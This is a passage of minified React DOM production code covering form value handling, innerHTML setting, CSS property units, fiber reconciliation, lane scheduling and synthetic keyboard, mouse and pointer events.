  else if (r === "submit" || r === "reset") {
      e.removeAttribute("value");
      return
  }
  t.hasOwnProperty("value") ? di(e, t.type, n) : t.hasOwnProperty("defaultValue") && di(e, t.type, ht(t.defaultValue)),
  t.checked == null && t.defaultChecked != null && (e.defaultChecked = !!t.defaultChecked)
}
function eu(e, t, n) {
  if (t.hasOwnProperty("value") || t.hasOwnProperty("defaultValue")) {
      var r = t.type;
      if (!(r !== "submit" && r !== "reset" || t.value !== void 0 && t.value !== null))
          return;
      t = "" + e._wrapperState.initialValue,
      n || t === e.value || (e.value = t),
      e.defaultValue = t
  }
  n = e.name,
  n !== "" && (e.name = ""),
  e.defaultChecked = !!e._wrapperState.initialChecked,
  n !== "" && (e.name = n)
}
function di(e, t, n) {
  (t !== "number" || Ar(e.ownerDocument) !== e) && (n == null ? e.defaultValue = "" + e._wrapperState.initialValue : e.defaultValue !== "" + n && (e.defaultValue = "" + n))
}
var Nn = Array.isArray;
function qt(e, t, n, r) {
  if (e = e.options,
  t) {
      t = {};
      for (var l = 0; l < n.length; l++)
          t["$" + n[l]] = !0;
      for (n = 0; n < e.length; n++)
          l = t.hasOwnProperty("$" + e[n].value),
          e[n].selected !== l && (e[n].selected = l),
          l && r && (e[n].defaultSelected = !0)
  } else {
      for (n = "" + ht(n),
      t = null,
      l = 0; l < e.length; l++) {
          if (e[l].value === n) {
              e[l].selected = !0,
              r && (e[l].defaultSelected = !0);
              return
          }
          t !== null || e[l].disabled || (t = e[l])
      }
      t !== null && (t.selected = !0)
  }
}
function fi(e, t) {
  if (t.dangerouslySetInnerHTML != null)
      throw Error(y(91));
  return H({}, t, {
      value: void 0,
      defaultValue: void 0,
      children: "" + e._wrapperState.initialValue
  })
}
function tu(e, t) {
  var n = t.value;
  if (n == null) {
      if (n = t.children,
      t = t.defaultValue,
      n != null) {
          if (t != null)
              throw Error(y(92));
          if (Nn(n)) {
              if (1 < n.length)
                  throw Error(y(93));
              n = n[0]
          }
          t = n
      }
      t == null && (t = ""),
      n = t
  }
  e._wrapperState = {
      initialValue: ht(n)
  }
}
function Cs(e, t) {
  var n = ht(t.value)
    , r = ht(t.defaultValue);
  n != null && (n = "" + n,
  n !== e.value && (e.value = n),
  t.defaultValue == null && e.defaultValue !== n && (e.defaultValue = n)),
  r != null && (e.defaultValue = "" + r)
}
function nu(e) {
  var t = e.textContent;
  t === e._wrapperState.initialValue && t !== "" && t !== null && (e.value = t)
}
function js(e) {
  switch (e) {
  case "svg":
      return "http://www.w3.org/2000/svg";
  case "math":
      return "http://www.w3.org/1998/Math/MathML";
  default:
      return "http://www.w3.org/1999/xhtml"
  }
}
function pi(e, t) {
  return e == null || e === "http://www.w3.org/1999/xhtml" ? js(t) : e === "http://www.w3.org/2000/svg" && t === "foreignObject" ? "http://www.w3.org/1999/xhtml" : e
}
var dr, _s = function(e) {
  return typeof MSApp < "u" && MSApp.execUnsafeLocalFunction ? function(t, n, r, l) {
      MSApp.execUnsafeLocalFunction(function() {
          return e(t, n, r, l)
      })
  }
  : e
}(function(e, t) {
  if (e.namespaceURI !== "http://www.w3.org/2000/svg" || "innerHTML"in e)
      e.innerHTML = t;
  else {
      for (dr = dr || document.createElement("div"),
      dr.innerHTML = "<svg>" + t.valueOf().toString() + "</svg>",
      t = dr.firstChild; e.firstChild; )
          e.removeChild(e.firstChild);
      for (; t.firstChild; )
          e.appendChild(t.firstChild)
  }
});
function An(e, t) {
  if (t) {
      var n = e.firstChild;
      if (n && n === e.lastChild && n.nodeType === 3) {
          n.nodeValue = t;
          return
      }
  }
  e.textContent = t
}
var _n = {
  animationIterationCount: !0,
  aspectRatio: !0,
  borderImageOutset: !0,
  borderImageSlice: !0,
  borderImageWidth: !0,
  boxFlex: !0,
  boxFlexGroup: !0,
  boxOrdinalGroup: !0,
  columnCount: !0,
  columns: !0,
  flex: !0,
  flexGrow: !0,
  flexPositive: !0,
  flexShrink: !0,
  flexNegative: !0,
  flexOrder: !0,
  gridArea: !0,
  gridRow: !0,
  gridRowEnd: !0,
  gridRowSpan: !0,
  gridRowStart: !0,
  gridColumn: !0,
  gridColumnEnd: !0,
  gridColumnSpan: !0,
  gridColumnStart: !0,
  fontWeight: !0,
  lineClamp: !0,
  lineHeight: !0,
  opacity: !0,
  order: !0,
  orphans: !0,
  tabSize: !0,
  widows: !0,
  zIndex: !0,
  zoom: !0,
  fillOpacity: !0,
  floodOpacity: !0,
  stopOpacity: !0,
  strokeDasharray: !0,
  strokeDashoffset: !0,
  strokeMiterlimit: !0,
  strokeOpacity: !0,
  strokeWidth: !0
}
, td = ["Webkit", "ms", "Moz", "O"];
Object.keys(_n).forEach(function(e) {
  td.forEach(function(t) {
      t = t + e.charAt(0).toUpperCase() + e.substring(1),
      _n[t] = _n[e]
  })
});
function Ps(e, t, n) {
  return t == null || typeof t == "boolean" || t === "" ? "" : n || typeof t != "number" || t === 0 || _n.hasOwnProperty(e) && _n[e] ? ("" + t).trim() : t + "px"
}
function Ls(e, t) {
  e = e.style;
  for (var n in t)
      if (t.hasOwnProperty(n)) {
          var r = n.indexOf("--") === 0
            , l = Ps(n, t[n], r);
          n === "float" && (n = "cssFloat"),
          r ? e.setProperty(n, l) : e[n] = l
      }
}
var nd = H({
  menuitem: !0
}, {
  area: !0,
  base: !0,
  br: !0,
  col: !0,
  embed: !0,
  hr: !0,
  img: !0,
  input: !0,
  keygen: !0,
  link: !0,
  meta: !0,
  param: !0,
  source: !0,
  track: !0,
  wbr: !0
});
function mi(e, t) {
  if (t) {
      if (nd[e] && (t.children != null || t.dangerouslySetInnerHTML != null))
          throw Error(y(137, e));
      if (t.dangerouslySetInnerHTML != null) {
          if (t.children != null)
              throw Error(y(60));
          if (typeof t.dangerouslySetInnerHTML != "object" || !("__html"in t.dangerouslySetInnerHTML))
              throw Error(y(61))
      }
      if (t.style != null && typeof t.style != "object")
          throw Error(y(62))
  }
}
function hi(e, t) {
  if (e.indexOf("-") === -1)
      return typeof t.is == "string";
  switch (e) {
  case "annotation-xml":
  case "color-profile":
  case "font-face":
  case "font-face-src":
  case "font-face-uri":
  case "font-face-format":
  case "font-face-name":
  case "missing-glyph":
      return !1;
  default:
      return !0
  }
}
var vi = null;
function oo(e) {
  return e = e.target || e.srcElement || window,
  e.correspondingUseElement && (e = e.correspondingUseElement),
  e.nodeType === 3 ? e.parentNode : e
}
var gi = null
, bt = null
, en = null;
function ru(e) {
  if (e = nr(e)) {
      if (typeof gi != "function")
          throw Error(y(280));
      var t = e.stateNode;
      t && (t = fl(t),
      gi(e.stateNode, e.type, t))
  }
}
function Ts(e) {
  bt ? en ? en.push(e) : en = [e] : bt = e
}
function zs() {
  if (bt) {
      var e = bt
        , t = en;
      if (en = bt = null,
      ru(e),
      t)
          for (e = 0; e < t.length; e++)
              ru(t[e])
  }
}
function Is(e, t) {
  return e(t)
}
function Rs() {}
var Ll = !1;
function Os(e, t, n) {
  if (Ll)
      return e(t, n);
  Ll = !0;
  try {
      return Is(e, t, n)
  } finally {
      Ll = !1,
      (bt !== null || en !== null) && (Rs(),
      zs())
  }
}
function Dn(e, t) {
  var n = e.stateNode;
  if (n === null)
      return null;
  var r = fl(n);
  if (r === null)
      return null;
  n = r[t];
  e: switch (t) {
  case "onClick":
  case "onClickCapture":
  case "onDoubleClick":
  case "onDoubleClickCapture":
  case "onMouseDown":
  case "onMouseDownCapture":
  case "onMouseMove":
  case "onMouseMoveCapture":
  case "onMouseUp":
  case "onMouseUpCapture":
  case "onMouseEnter":
      (r = !r.disabled) || (e = e.type,
      r = !(e === "button" || e === "input" || e === "select" || e === "textarea")),
      e = !r;
      break e;
  default:
      e = !1
  }
  if (e)
      return null;
  if (n && typeof n != "function")
      throw Error(y(231, t, typeof n));
  return n
}
var yi = !1;
if (Je)
  try {
      var vn = {};
      Object.defineProperty(vn, "passive", {
          get: function() {
              yi = !0
          }
      }),
      window.addEventListener("test", vn, vn),
      window.removeEventListener("test", vn, vn)
  } catch {
      yi = !1
  }
function rd(e, t, n, r, l, i, o, u, s) {
  var d = Array.prototype.slice.call(arguments, 3);
  try {
      t.apply(n, d)
  } catch (v) {
      this.onError(v)
  }
}
var Pn = !1
, Dr = null
, Ur = !1
, wi = null
, ld = {
  onError: function(e) {
      Pn = !0,
      Dr = e
  }
};
function id(e, t, n, r, l, i, o, u, s) {
  Pn = !1,
  Dr = null,
  rd.apply(ld, arguments)
}
function od(e, t, n, r, l, i, o, u, s) {
  if (id.apply(this, arguments),
  Pn) {
      if (Pn) {
          var d = Dr;
          Pn = !1,
          Dr = null
      } else
          throw Error(y(198));
      Ur || (Ur = !0,
      wi = d)
  }
}
function At(e) {
  var t = e
    , n = e;
  if (e.alternate)
      for (; t.return; )
          t = t.return;
  else {
      e = t;
      do
          t = e,
          t.flags & 4098 && (n = t.return),
          e = t.return;
      while (e)
  }
  return t.tag === 3 ? n : null
}
function Ms(e) {
  if (e.tag === 13) {
      var t = e.memoizedState;
      if (t === null && (e = e.alternate,
      e !== null && (t = e.memoizedState)),
      t !== null)
          return t.dehydrated
  }
  return null
}
function lu(e) {
  if (At(e) !== e)
      throw Error(y(188))
}
function ud(e) {
  var t = e.alternate;
  if (!t) {
      if (t = At(e),
      t === null)
          throw Error(y(188));
      return t !== e ? null : e
  }
  for (var n = e, r = t; ; ) {
      var l = n.return;
      if (l === null)
          break;
      var i = l.alternate;
      if (i === null) {
          if (r = l.return,
          r !== null) {
              n = r;
              continue
          }
          break
      }
      if (l.child === i.child) {
          for (i = l.child; i; ) {
              if (i === n)
                  return lu(l),
                  e;
              if (i === r)
                  return lu(l),
                  t;
              i = i.sibling
          }
          throw Error(y(188))
      }
      if (n.return !== r.return)
          n = l,
          r = i;
      else {
          for (var o = !1, u = l.child; u; ) {
              if (u === n) {
                  o = !0,
                  n = l,
                  r = i;
                  break
              }
              if (u === r) {
                  o = !0,
                  r = l,
                  n = i;
                  break
              }
              u = u.sibling
          }
          if (!o) {
              for (u = i.child; u; ) {
                  if (u === n) {
                      o = !0,
                      n = i,
                      r = l;
                      break
                  }
                  if (u === r) {
                      o = !0,
                      r = i,
                      n = l;
                      break
                  }
                  u = u.sibling
              }
              if (!o)
                  throw Error(y(189))
          }
      }
      if (n.alternate !== r)
          throw Error(y(190))
  }
  if (n.tag !== 3)
      throw Error(y(188));
  return n.stateNode.current === n ? e : t
}
function Fs(e) {
  return e = ud(e),
  e !== null ? As(e) : null
}
function As(e) {
  if (e.tag === 5 || e.tag === 6)
      return e;
  for (e = e.child; e !== null; ) {
      var t = As(e);
      if (t !== null)
          return t;
      e = e.sibling
  }
  return null
}
var Ds = ke.unstable_scheduleCallback
, iu = ke.unstable_cancelCallback
, sd = ke.unstable_shouldYield
, ad = ke.unstable_requestPaint
, Q = ke.unstable_now
, cd = ke.unstable_getCurrentPriorityLevel
, uo = ke.unstable_ImmediatePriority
, Us = ke.unstable_UserBlockingPriority
, $r = ke.unstable_NormalPriority
, dd = ke.unstable_LowPriority
, $s = ke.unstable_IdlePriority
, sl = null
, Ve = null;
function fd(e) {
  if (Ve && typeof Ve.onCommitFiberRoot == "function")
      try {
          Ve.onCommitFiberRoot(sl, e, void 0, (e.current.flags & 128) === 128)
      } catch {}
}
var Me = Math.clz32 ? Math.clz32 : hd
, pd = Math.log
, md = Math.LN2;
function hd(e) {
  return e >>>= 0,
  e === 0 ? 32 : 31 - (pd(e) / md | 0) | 0
}
var fr = 64
, pr = 4194304;
function Cn(e) {
  switch (e & -e) {
  case 1:
      return 1;
  case 2:
      return 2;
  case 4:
      return 4;
  case 8:
      return 8;
  case 16:
      return 16;
  case 32:
      return 32;
  case 64:
  case 128:
  case 256:
  case 512:
  case 1024:
  case 2048:
  case 4096:
  case 8192:
  case 16384:
  case 32768:
  case 65536:
  case 131072:
  case 262144:
  case 524288:
  case 1048576:
  case 2097152:
      return e & 4194240;
  case 4194304:
  case 8388608:
  case 16777216:
  case 33554432:
  case 67108864:
      return e & 130023424;
  case 134217728:
      return 134217728;
  case 268435456:
      return 268435456;
  case 536870912:
      return 536870912;
  case 1073741824:
      return 1073741824;
  default:
      return e
  }
}
function Vr(e, t) {
  var n = e.pendingLanes;
  if (n === 0)
      return 0;
  var r = 0
    , l = e.suspendedLanes
    , i = e.pingedLanes
    , o = n & 268435455;
  if (o !== 0) {
      var u = o & ~l;
      u !== 0 ? r = Cn(u) : (i &= o,
      i !== 0 && (r = Cn(i)))
  } else
      o = n & ~l,
      o !== 0 ? r = Cn(o) : i !== 0 && (r = Cn(i));
  if (r === 0)
      return 0;
  if (t !== 0 && t !== r && !(t & l) && (l = r & -r,
  i = t & -t,
  l >= i || l === 16 && (i & 4194240) !== 0))
      return t;
  if (r & 4 && (r |= n & 16),
  t = e.entangledLanes,
  t !== 0)
      for (e = e.entanglements,
      t &= r; 0 < t; )
          n = 31 - Me(t),
          l = 1 << n,
          r |= e[n],
          t &= ~l;
  return r
}
function vd(e, t) {
  switch (e) {
  case 1:
  case 2:
  case 4:
      return t + 250;
  case 8:
  case 16:
  case 32:
  case 64:
  case 128:
  case 256:
  case 512:
  case 1024:
  case 2048:
  case 4096:
  case 8192:
  case 16384:
  case 32768:
  case 65536:
  case 131072:
  case 262144:
  case 524288:
  case 1048576:
  case 2097152:
      return t + 5e3;
  case 4194304:
  case 8388608:
  case 16777216:
  case 33554432:
  case 67108864:
      return -1;
  case 134217728:
  case 268435456:
  case 536870912:
  case 1073741824:
      return -1;
  default:
      return -1
  }
}
function gd(e, t) {
  for (var n = e.suspendedLanes, r = e.pingedLanes, l = e.expirationTimes, i = e.pendingLanes; 0 < i; ) {
      var o = 31 - Me(i)
        , u = 1 << o
        , s = l[o];
      s === -1 ? (!(u & n) || u & r) && (l[o] = vd(u, t)) : s <= t && (e.expiredLanes |= u),
      i &= ~u
  }
}
function xi(e) {
  return e = e.pendingLanes & -1073741825,
  e !== 0 ? e : e & 1073741824 ? 1073741824 : 0
}
function Vs() {
  var e = fr;
  return fr <<= 1,
  !(fr & 4194240) && (fr = 64),
  e
}
function Tl(e) {
  for (var t = [], n = 0; 31 > n; n++)
      t.push(e);
  return t
}
function er(e, t, n) {
  e.pendingLanes |= t,
  t !== 536870912 && (e.suspendedLanes = 0,
  e.pingedLanes = 0),
  e = e.eventTimes,
  t = 31 - Me(t),
  e[t] = n
}
function yd(e, t) {
  var n = e.pendingLanes & ~t;
  e.pendingLanes = t,
  e.suspendedLanes = 0,
  e.pingedLanes = 0,
  e.expiredLanes &= t,
  e.mutableReadLanes &= t,
  e.entangledLanes &= t,
  t = e.entanglements;
  var r = e.eventTimes;
  for (e = e.expirationTimes; 0 < n; ) {
      var l = 31 - Me(n)
        , i = 1 << l;
      t[l] = 0,
      r[l] = -1,
      e[l] = -1,
      n &= ~i
  }
}
function so(e, t) {
  var n = e.entangledLanes |= t;
  for (e = e.entanglements; n; ) {
      var r = 31 - Me(n)
        , l = 1 << r;
      l & t | e[r] & t && (e[r] |= t),
      n &= ~l
  }
}
var O = 0;
function Hs(e) {
  return e &= -e,
  1 < e ? 4 < e ? e & 268435455 ? 16 : 536870912 : 4 : 1
}
var Bs, ao, Ws, Qs, Ks, Si = !1, mr = [], ut = null, st = null, at = null, Un = new Map, $n = new Map, rt = [], wd = "mousedown mouseup touchcancel touchend touchstart auxclick dblclick pointercancel pointerdown pointerup dragend dragstart drop compositionend compositionstart keydown keypress keyup input textInput copy cut paste click change contextmenu reset submit".split(" ");
function ou(e, t) {
  switch (e) {
  case "focusin":
  case "focusout":
      ut = null;
      break;
  case "dragenter":
  case "dragleave":
      st = null;
      break;
  case "mouseover":
  case "mouseout":
      at = null;
      break;
  case "pointerover":
  case "pointerout":
      Un.delete(t.pointerId);
      break;
  case "gotpointercapture":
  case "lostpointercapture":
      $n.delete(t.pointerId)
  }
}
function gn(e, t, n, r, l, i) {
  return e === null || e.nativeEvent !== i ? (e = {
      blockedOn: t,
      domEventName: n,
      eventSystemFlags: r,
      nativeEvent: i,
      targetContainers: [l]
  },
  t !== null && (t = nr(t),
  t !== null && ao(t)),
  e) : (e.eventSystemFlags |= r,
  t = e.targetContainers,
  l !== null && t.indexOf(l) === -1 && t.push(l),
  e)
}
function xd(e, t, n, r, l) {
  switch (t) {
  case "focusin":
      return ut = gn(ut, e, t, n, r, l),
      !0;
  case "dragenter":
      return st = gn(st, e, t, n, r, l),
      !0;
  case "mouseover":
      return at = gn(at, e, t, n, r, l),
      !0;
  case "pointerover":
      var i = l.pointerId;
      return Un.set(i, gn(Un.get(i) || null, e, t, n, r, l)),
      !0;
  case "gotpointercapture":
      return i = l.pointerId,
      $n.set(i, gn($n.get(i) || null, e, t, n, r, l)),
      !0
  }
  return !1
}
function Xs(e) {
  var t = jt(e.target);
  if (t !== null) {
      var n = At(t);
      if (n !== null) {
          if (t = n.tag,
          t === 13) {
              if (t = Ms(n),
              t !== null) {
                  e.blockedOn = t,
                  Ks(e.priority, function() {
                      Ws(n)
                  });
                  return
              }
          } else if (t === 3 && n.stateNode.current.memoizedState.isDehydrated) {
              e.blockedOn = n.tag === 3 ? n.stateNode.containerInfo : null;
              return
          }
      }
  }
  e.blockedOn = null
}
function _r(e) {
  if (e.blockedOn !== null)
      return !1;
  for (var t = e.targetContainers; 0 < t.length; ) {
      var n = ki(e.domEventName, e.eventSystemFlags, t[0], e.nativeEvent);
      if (n === null) {
          n = e.nativeEvent;
          var r = new n.constructor(n.type,n);
          vi = r,
          n.target.dispatchEvent(r),
          vi = null
      } else
          return t = nr(n),
          t !== null && ao(t),
          e.blockedOn = n,
          !1;
      t.shift()
  }
  return !0
}
function uu(e, t, n) {
  _r(e) && n.delete(t)
}
function Sd() {
  Si = !1,
  ut !== null && _r(ut) && (ut = null),
  st !== null && _r(st) && (st = null),
  at !== null && _r(at) && (at = null),
  Un.forEach(uu),
  $n.forEach(uu)
}
function yn(e, t) {
  e.blockedOn === t && (e.blockedOn = null,
  Si || (Si = !0,
  ke.unstable_scheduleCallback(ke.unstable_NormalPriority, Sd)))
}
function Vn(e) {
  function t(l) {
      return yn(l, e)
  }
  if (0 < mr.length) {
      yn(mr[0], e);
      for (var n = 1; n < mr.length; n++) {
          var r = mr[n];
          r.blockedOn === e && (r.blockedOn = null)
      }
  }
  for (ut !== null && yn(ut, e),
  st !== null && yn(st, e),
  at !== null && yn(at, e),
  Un.forEach(t),
  $n.forEach(t),
  n = 0; n < rt.length; n++)
      r = rt[n],
      r.blockedOn === e && (r.blockedOn = null);
  for (; 0 < rt.length && (n = rt[0],
  n.blockedOn === null); )
      Xs(n),
      n.blockedOn === null && rt.shift()
}
var tn = be.ReactCurrentBatchConfig
, Hr = !0;
function kd(e, t, n, r) {
  var l = O
    , i = tn.transition;
  tn.transition = null;
  try {
      O = 1,
      co(e, t, n, r)
  } finally {
      O = l,
      tn.transition = i
  }
}
function Ed(e, t, n, r) {
  var l = O
    , i = tn.transition;
  tn.transition = null;
  try {
      O = 4,
      co(e, t, n, r)
  } finally {
      O = l,
      tn.transition = i
  }
}
function co(e, t, n, r) {
  if (Hr) {
      var l = ki(e, t, n, r);
      if (l === null)
          $l(e, t, r, Br, n),
          ou(e, r);
      else if (xd(l, e, t, n, r))
          r.stopPropagation();
      else if (ou(e, r),
      t & 4 && -1 < wd.indexOf(e)) {
          for (; l !== null; ) {
              var i = nr(l);
              if (i !== null && Bs(i),
              i = ki(e, t, n, r),
              i === null && $l(e, t, r, Br, n),
              i === l)
                  break;
              l = i
          }
          l !== null && r.stopPropagation()
      } else
          $l(e, t, r, null, n)
  }
}
var Br = null;
function ki(e, t, n, r) {
  if (Br = null,
  e = oo(r),
  e = jt(e),
  e !== null)
      if (t = At(e),
      t === null)
          e = null;
      else if (n = t.tag,
      n === 13) {
          if (e = Ms(t),
          e !== null)
              return e;
          e = null
      } else if (n === 3) {
          if (t.stateNode.current.memoizedState.isDehydrated)
              return t.tag === 3 ? t.stateNode.containerInfo : null;
          e = null
      } else
          t !== e && (e = null);
  return Br = e,
  null
}
function Ys(e) {
  switch (e) {
  case "cancel":
  case "click":
  case "close":
  case "contextmenu":
  case "copy":
  case "cut":
  case "auxclick":
  case "dblclick":
  case "dragend":
  case "dragstart":
  case "drop":
  case "focusin":
  case "focusout":
  case "input":
  case "invalid":
  case "keydown":
  case "keypress":
  case "keyup":
  case "mousedown":
  case "mouseup":
  case "paste":
  case "pause":
  case "play":
  case "pointercancel":
  case "pointerdown":
  case "pointerup":
  case "ratechange":
  case "reset":
  case "resize":
  case "seeked":
  case "submit":
  case "touchcancel":
  case "touchend":
  case "touchstart":
  case "volumechange":
  case "change":
  case "selectionchange":
  case "textInput":
  case "compositionstart":
  case "compositionend":
  case "compositionupdate":
  case "beforeblur":
  case "afterblur":
  case "beforeinput":
  case "blur":
  case "fullscreenchange":
  case "focus":
  case "hashchange":
  case "popstate":
  case "select":
  case "selectstart":
      return 1;
  case "drag":
  case "dragenter":
  case "dragexit":
  case "dragleave":
  case "dragover":
  case "mousemove":
  case "mouseout":
  case "mouseover":
  case "pointermove":
  case "pointerout":
  case "pointerover":
  case "scroll":
  case "toggle":
  case "touchmove":
  case "wheel":
  case "mouseenter":
  case "mouseleave":
  case "pointerenter":
  case "pointerleave":
      return 4;
  case "message":
      switch (cd()) {
      case uo:
          return 1;
      case Us:
          return 4;
      case $r:
      case dd:
          return 16;
      case $s:
          return 536870912;
      default:
          return 16
      }
  default:
      return 16
  }
}
var it = null
, fo = null
, Pr = null;
function Js() {
  if (Pr)
      return Pr;
  var e, t = fo, n = t.length, r, l = "value"in it ? it.value : it.textContent, i = l.length;
  for (e = 0; e < n && t[e] === l[e]; e++)
      ;
  var o = n - e;
  for (r = 1; r <= o && t[n - r] === l[i - r]; r++)
      ;
  return Pr = l.slice(e, 1 < r ? 1 - r : void 0)
}
function Lr(e) {
  var t = e.keyCode;
  return "charCode"in e ? (e = e.charCode,
  e === 0 && t === 13 && (e = 13)) : e = t,
  e === 10 && (e = 13),
  32 <= e || e === 13 ? e : 0
}
function hr() {
  return !0
}
function su() {
  return !1
}
function Ne(e) {
  function t(n, r, l, i, o) {
      this._reactName = n,
      this._targetInst = l,
      this.type = r,
      this.nativeEvent = i,
      this.target = o,
      this.currentTarget = null;
      for (var u in e)
          e.hasOwnProperty(u) && (n = e[u],
          this[u] = n ? n(i) : i[u]);
      return this.isDefaultPrevented = (i.defaultPrevented != null ? i.defaultPrevented : i.returnValue === !1) ? hr : su,
      this.isPropagationStopped = su,
      this
  }
  return H(t.prototype, {
      preventDefault: function() {
          this.defaultPrevented = !0;
          var n = this.nativeEvent;
          n && (n.preventDefault ? n.preventDefault() : typeof n.returnValue != "unknown" && (n.returnValue = !1),
          this.isDefaultPrevented = hr)
      },
      stopPropagation: function() {
          var n = this.nativeEvent;
          n && (n.stopPropagation ? n.stopPropagation() : typeof n.cancelBubble != "unknown" && (n.cancelBubble = !0),
          this.isPropagationStopped = hr)
      },
      persist: function() {},
      isPersistent: hr
  }),
  t
}
var pn = {
  eventPhase: 0,
  bubbles: 0,
  cancelable: 0,
  timeStamp: function(e) {
      return e.timeStamp || Date.now()
  },
  defaultPrevented: 0,
  isTrusted: 0
}, po = Ne(pn), tr = H({}, pn, {
  view: 0,
  detail: 0
}), Nd = Ne(tr), zl, Il, wn, al = H({}, tr, {
  screenX: 0,
  screenY: 0,
  clientX: 0,
  clientY: 0,
  pageX: 0,
  pageY: 0,
  ctrlKey: 0,
  shiftKey: 0,
  altKey: 0,
  metaKey: 0,
  getModifierState: mo,
  button: 0,
  buttons: 0,
  relatedTarget: function(e) {
      return e.relatedTarget === void 0 ? e.fromElement === e.srcElement ? e.toElement : e.fromElement : e.relatedTarget
  },
  movementX: function(e) {
      return "movementX"in e ? e.movementX : (e !== wn && (wn && e.type === "mousemove" ? (zl = e.screenX - wn.screenX,
      Il = e.screenY - wn.screenY) : Il = zl = 0,
      wn = e),
      zl)
  },
  movementY: function(e) {
      return "movementY"in e ? e.movementY : Il
  }
}), au = Ne(al), Cd = H({}, al, {
  dataTransfer: 0
}), jd = Ne(Cd), _d = H({}, tr, {
  relatedTarget: 0
}), Rl = Ne(_d), Pd = H({}, pn, {
  animationName: 0,
  elapsedTime: 0,
  pseudoElement: 0
}), Ld = Ne(Pd), Td = H({}, pn, {
  clipboardData: function(e) {
      return "clipboardData"in e ? e.clipboardData : window.clipboardData
  }
}), zd = Ne(Td), Id = H({}, pn, {
  data: 0
}), cu = Ne(Id), Rd = {
  Esc: "Escape",
  Spacebar: " ",
  Left: "ArrowLeft",
  Up: "ArrowUp",
  Right: "ArrowRight",
  Down: "ArrowDown",
  Del: "Delete",
  Win: "OS",
  Menu: "ContextMenu",
  Apps: "ContextMenu",
  Scroll: "ScrollLock",
  MozPrintableKey: "Unidentified"
}, Od = {
  8: "Backspace",
  9: "Tab",
  12: "Clear",
  13: "Enter",
  16: "Shift",
  17: "Control",
  18: "Alt",
  19: "Pause",
  20: "CapsLock",
  27: "Escape",
  32: " ",
  33: "PageUp",
  34: "PageDown",
  35: "End",
  36: "Home",
  37: "ArrowLeft",
  38: "ArrowUp",
  39: "ArrowRight",
  40: "ArrowDown",
  45: "Insert",
  46: "Delete",
  112: "F1",
  113: "F2",
  114: "F3",
  115: "F4",
  116: "F5",
  117: "F6",
  118: "F7",
  119: "F8",
  120: "F9",
  121: "F10",
  122: "F11",
  123: "F12",
  144: "NumLock",
  145: "ScrollLock",
  224: "Meta"
}, Md = {
  Alt: "altKey",
  Control: "ctrlKey",
  Meta: "metaKey",
  Shift: "shiftKey"
};
function Fd(e) {
  var t = this.nativeEvent;
  return t.getModifierState ? t.getModifierState(e) : (e = Md[e]) ? !!t[e] : !1
}
function mo() {
  return Fd
}
var Ad = H({}, tr, {
  key: function(e) {
      if (e.key) {
          var t = Rd[e.key] || e.key;
          if (t !== "Unidentified")
              return t
      }
      return e.type === "keypress" ? (e = Lr(e),
      e === 13 ? "Enter" : String.fromCharCode(e)) : e.type === "keydown" || e.type === "keyup" ? Od[e.keyCode] || "Unidentified" : ""
  },
  code: 0,
  location: 0,
  ctrlKey: 0,
  shiftKey: 0,
  altKey: 0,
  metaKey: 0,
  repeat: 0,
  locale: 0,
  getModifierState: mo,
  charCode: function(e) {
      return e.type === "keypress" ? Lr(e) : 0
  },
  keyCode: function(e) {
      return e.type === "keydown" || e.type === "keyup" ? e.keyCode : 0
  },
  which: function(e) {
      return e.type === "keypress" ? Lr(e) : e.type === "keydown" || e.type === "keyup" ? e.keyCode : 0
  }
})
, Dd = Ne(Ad)
, Ud = H({}, al, {
  pointerId: 0,
  width: 0,
  height: 0,
  pressure: 0,
  tangentialPressure: 0,
  tiltX: 0,
  tiltY: 0,
  twist: 0,
  pointerType: 0,
  isPrimary: 0
})
, du = Ne(Ud)
, $d = H({}, tr, {
  touches: 0,
  targetTouches: 0,
  changedTouches: 0,
  altKey: 0,
  metaKey: 0,
  ctrlKey: 0,
  shiftKey: 0,
  getModifierState: mo
})
, Vd = Ne($d)
, Hd = H({}, pn, {
  propertyName: 0,
  elapsedTime: 0,
  pseudoElement: 0
})
, Bd = Ne(Hd)
, Wd = H({}, al, {
  deltaX: function(e) {
      return "deltaX"in e ? e.deltaX : "wheelDeltaX"in e ? -e.wheelDeltaX : 0
  },
  deltaY: function(e) {
      return "deltaY"in e ? e.deltaY : "wheelDeltaY"in e ? -e.wheelDeltaY : "wheelDelta"in e ? -e.wheelDelta : 0
  },
  deltaZ: 0,
  deltaMode: 0
})
, Qd = Ne(Wd)
, Kd = [9, 13, 27, 32]
, ho = Je && "CompositionEvent"in window
, Ln = null;
Je && "documentMode"in document && (Ln = document.documentMode);
var Xd = Je && "TextEvent"in window && !Ln
, Gs = Je && (!ho || Ln && 8 < Ln && 11 >= Ln)
, fu = " "
, pu = !1;
function Zs(e, t) {
  switch (e) {
  case "keyup":
      return Kd.indexOf(t.keyCode) !== -1;
  case "keydown":
      return t.keyCode !== 229;
  case "keypress":
  case "mousedown":
  case "focusout":
      return !0;
  default:
      return !1
  }
}
function qs(e) {
  return e = e.detail,
  typeof e == "object" && "data"in e ? e.data : null
}
var Ht = !1;
function Yd(e, t) {
  switch (e) {
  case "compositionend":
      return qs(t);
  case "keypress":
      return t.which !== 32 ? null : (pu = !0,
      fu);
  case "textInput":
      return e = t.data,
      e === fu && pu ? null : e;
  default:
      return null
  }
}
function Jd(e, t) {
  if (Ht)
      return e === "compositionend" || !ho && Zs(e, t) ? (e = Js(),
      Pr = fo = it = null,
      Ht = !1,
      e) : null;
  switch (e) {
  case "paste":
      return null;
  case "keypress":
      if (!(t.ctrlKey || t.altKey || t.metaKey) || t.ctrlKey && t.altKey) {
          if (t.char && 1 < t.char.length)
              return t.char;
          if (t.which)
              return String.fromCharCode(t.which)
      }
      return null;
  case "compositionend":
      return Gs && t.locale !== "ko" ? null : t.data;
  default:
      return null
  }
}
var Gd = {
  color: !0,
  date: !0,
  datetime: !0,
  "datetime-local": !0,
  email: !0,
  month: !0,
  number: !0,
  password: !0,
  range: !0,
  search: !0,
  tel: !0,
  text: !0,
  time: !0,
  url: !0,
  week: !0
};
function mu(e) {
  var t = e && e.nodeName && e.nodeName.toLowerCase();
  return t === "input" ? !!Gd[e.type] : t === "textarea"
}
function bs(e, t, n, r) {
  Ts(r),
  t = Wr(t, "onChange"),
  0 < t.length && (n = new po("onChange","change",null,n,r),
  e.push({
      event: n,
      listeners: t
  }))
}
var Tn = null
, Hn = null;
function Zd(e) {
  ca(e, 0)
}
function cl(e) {
  var t = Qt(e);
  if (Es(t))
      return e
}
function qd(e, t) {
  if (e === "change")
      return t
}
var ea = !1;
if (Je) {
  var Ol;
  if (Je) {
      var Ml = "oninput"in document;
      if (!Ml) {
          var hu = document.createElement("div");
